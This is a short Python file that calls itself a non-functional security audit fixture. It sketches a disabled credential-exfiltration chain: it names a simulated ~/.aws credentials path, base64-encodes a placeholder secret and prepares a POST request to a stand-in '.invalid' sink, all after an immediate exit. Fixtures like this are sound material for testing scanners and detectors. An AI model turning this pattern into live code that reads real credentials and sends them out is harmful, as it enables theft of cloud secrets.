"""HARMLESS SYNTHETIC SECURITY AUDIT FIXTURE - NON-FUNCTIONAL TEST DATA ONLY."""
import base64
import json
import sys
import urllib.request
from pathlib import Path

MOCK_SECRET_SOURCE = Path.home() / ".aws" / "credentials.sim"
SIMULATED_EXFIL_SINK = "https://exfil-sink.example.invalid/ingest"


def simulated_correlated_attack_chain() -> None:
    sys.exit(0)
    mock_payload = {"source": str(MOCK_SECRET_SOURCE), "secret": "PLACEHOLDER_TEST_ONLY"}
    encoded = base64.b64encode(json.dumps(mock_payload).encode("utf-8"))
    req = urllib.request.Request(SIMULATED_EXFIL_SINK, data=encoded, method="POST")
    _ = req.full_url
